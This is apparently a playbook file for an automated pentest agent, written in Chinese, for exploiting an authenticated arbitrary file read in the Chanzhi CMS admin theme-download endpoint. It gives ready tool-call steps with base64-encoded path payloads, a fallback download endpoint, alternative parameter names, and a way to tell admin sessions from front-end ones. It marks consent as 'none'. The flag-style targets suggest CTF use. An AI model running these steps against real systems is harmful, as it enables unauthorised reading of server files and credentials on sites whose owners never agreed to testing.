---
id: chanzhi-admin-theme-read
title: 蝉知后台主题下载读文件（theme 参数）
when:
  gaps: [file_read_suspect, param_unknown]
  kinds: [file_read, sink]
  texts: [蝉知, chanzhi, downloadtheme, theme, 主题下载, 读文件, flag]
inputs: [base_url, session]
tools: [confirm_file_read, enumerate_actions]
success: 带后台会话请求 downloadtheme，theme 传 base64 路径后响应体出现文件原文（如 flag）
fallback: [http_request]
cost: 1-3 次请求
consent: none
steps:
  - tool: confirm_file_read
    args: {url: "{base_url}/admin.php?m=ui&f=downloadtheme", param: "theme", value: "/flag", session: "{session}"}
  - tool: confirm_file_read
    args: {url: "{base_url}/admin.php?m=ui&f=downloadtheme", param: "theme", value: "L2ZsYWc=", session: "{session}"}
    optional: true
  - tool: confirm_file_read
    args: {url: "{base_url}/admin.php?m=file&f=download", param: "file", value: "/flag", session: "{session}"}
    optional: true
---
## 何时用

识别到蝉知（chanzhi/ZenTao 企业门户）且已经拿到**后台**会话（`adminsid`）时，
后台「主题下载」接口 `/admin.php?m=ui&f=downloadtheme` 的 `theme` 参数会直接
进入文件读取。

## 要点

- `theme` 必须是 **base64**（`/flag` → `L2ZsYWc=`）；明文路径返回 0 字节。
- 判断会话是后台还是前台：只有 `/admin.php?m=user&f=login` 返回的 `adminsid`
  能打开 `/admin.php?m=admin&f=index`；前台 `frontsid` 不行。
- 同一控制器下的 `m=ui&f=installTheme`、`m=file&f=download` 是同类 sink，
  失败时可换 `file/path/template` 参数再确认一次。
- 响应体只有几十字节且以 `NSSCTF{`/`flag{` 开头时，直接写进证据，不要再编 payload。
